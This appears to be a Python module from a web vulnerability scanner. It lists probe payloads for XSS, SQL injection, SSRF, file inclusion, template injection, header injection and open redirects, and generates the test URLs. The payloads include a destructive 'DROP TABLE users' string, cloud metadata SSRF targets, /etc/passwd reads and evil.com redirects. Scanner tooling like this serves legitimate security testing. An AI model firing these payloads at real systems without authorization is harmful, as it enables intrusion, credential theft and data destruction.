"""
Payloads & mutation strategies per vulnerability class.

Each function yields candidate mutations for a given endpoint+param pair.
Mutations are deterministic, bounded, and avoid destructive payloads unless
the caller explicitly opts in via --destructive flag.
"""
from __future__ import annotations
import re
from typing import Any


XSS_PAYLOADS = [
    "$VF_XSS$",          # marker injected into reflection probe
    "<script>$VF_XSS$</script>",
    "javascript:$VF_XSS$",
    "onerror=$VF_XSS$",
    '"><img src=x onerror="$VF_XSS$">',
    '"><svg/onload="$VF_XSS$">',
]

SQLI_PAYLOADS = [
    "' OR '1'='1",
    "1' OR 1=1 -- ",
    "1' UNION SELECT null -- ",
    "'; WAITFOR DELAY '0:0:5' --",
    "1; DROP TABLE users --",  # flagged as destructive by default; only used with --destructive
]

SSRF_HOSTS = [
    "http://169.254.169.254/latest/meta-data/",
    "http://10.0.0.1/admin",
    "http://metadata.google.internal/computeMetadata/v1/",
    "http://localhost:8080/",
]

LFI_PATHS = [
    "../../../../etc/passwd",
    "..\\..\\..\\windows/system32\\drivers\\etc\\hosts",
    "php://filter/convert.base64-encode/resource=index.php",
    "file:///etc/passwd",
]

SSTI_MARKERS = ["{{7*7*7*7*7}}", "${7*7*7*7*7}", "#{7*7*7*7*7}"]

HEADER_INJECTION_NEWLINES = [
    "attacker.com\r\nX-Real-IP: 127.0.0.1\r\nX-Forwarded-For: 127.0.0.1",
]

CACHE_POISON_MARKERS = ["VULNFORGE_POISON_TEST"]


def _swap_query_param(url: str, param: str, new_value: str) -> str:
    """Replace the value of *param* in the query string of *url*, or append it if absent."""
    from urllib.parse import urlparse, urlencode, parse_qs, urlunparse
    parsed = urlparse(url)
    qs = parsed.query
    if not qs:
        return f"{url}?{param}={new_value}"
    params = parse_qs(qs, keep_blank_values=True)
    params[param] = [new_value]
    new_qs = urlencode(params, doseq=True)
    return urlunparse((parsed.scheme, parsed.netloc, parsed.path, parsed.params, new_qs, parsed.fragment))


def generate_candidates(endpoint: str, param: str | None, klass: str, *, role: str | None = None, destructive: bool = False) -> list[dict[str, Any]]:
    """Return list of mutations to send against `endpoint`."""
    out: list[dict[str, Any]] = []
    base_url = endpoint.rstrip("/")
    if klass == "xss" and param:
        for p in XSS_PAYLOADS:
            url = _swap_query_param(base_url, param, p)
            out.append({"url": url, "klass": klass, "param": param, "payload": p})
    elif klass == "sqli" and param:
        for p in SQLI_PAYLOADS:
            if not destructive and "DROP" in p.upper():
                continue
            url = _swap_query_param(base_url, param, p)
            out.append({"url": url, "klass": klass, "param": param, "payload": p})
    elif klass == "ssrf" and param:
        for h in SSRF_HOSTS:
            url = _swap_query_param(base_url, param, h)
            out.append({"url": url, "klass": klass, "param": param, "payload": h})
    elif klass == "lfi" and param:
        for fpath in LFI_PATHS:
            url = _swap_query_param(base_url, param, fpath)
            out.append({"url": url, "klass": klass, "param": param, "payload": fpath})
    elif klass == "ssti" and param:
        for m in SSTI_MARKERS:
            url = _swap_query_param(base_url, param, m)
            out.append({"url": url, "klass": klass, "param": param, "payload": m})
    elif klass == "host_header_injection":
        for h in HEADER_INJECTION_NEWLINES:
            out.append({"url": base_url, "klass": klass, "param": "Host", "payload": h, "extra_headers": {"Host": h}, "candidate_id": "_HOST_" + h.replace("\r\n", "-")})
    elif klass == "cache_poisoning" and param:
        for m in CACHE_POISON_MARKERS:
            url = _swap_query_param(base_url, param, m)
            out.append({"url": url, "klass": klass, "param": param, "payload": m, "extra_headers": {f"X-Custom-{klass}": m}})
    elif klass == "open_redirect" and param:
        # Open redirect: inject protocol-relative or absolute URL into redirect-param
        redirect_targets = [
            "//evil.com",
            "http://evil.com",
            "https://malicious.example.com",
        ]
        for target in redirect_targets:
            url = _swap_query_param(base_url, param, target)
            out.append({"url": url, "klass": klass, "param": param, "payload": target})
    elif klass == "idor":
        # IDOR: probe path-parameter resources for PII exposure (no auth required)
        from urllib.parse import urlparse
        parsed = urlparse(base_url)
        path_parts = [p for p in parsed.path.split("/") if p]
        # Look for a numeric segment in the path (e.g. /profile/1 -> swap 1 -> 2)
        new_path_parts = []
        idor_found = False
        for part in path_parts:
            if part.isdigit():
                # Swap to a different ID
                alt_id = str(int(part) + 1) if int(part) < 9999 else str(int(part) - 1)
                new_path_parts.append(alt_id)
                idor_found = True
            else:
                new_path_parts.append(part)
        if idor_found:
            alt_url = f"{parsed.scheme}://{parsed.netloc}/{'/'.join(new_path_parts)}"
            if alt_url != base_url:
                out.append({"url": alt_url, "klass": "idor", "param": "path", "payload": alt_url})
    return out
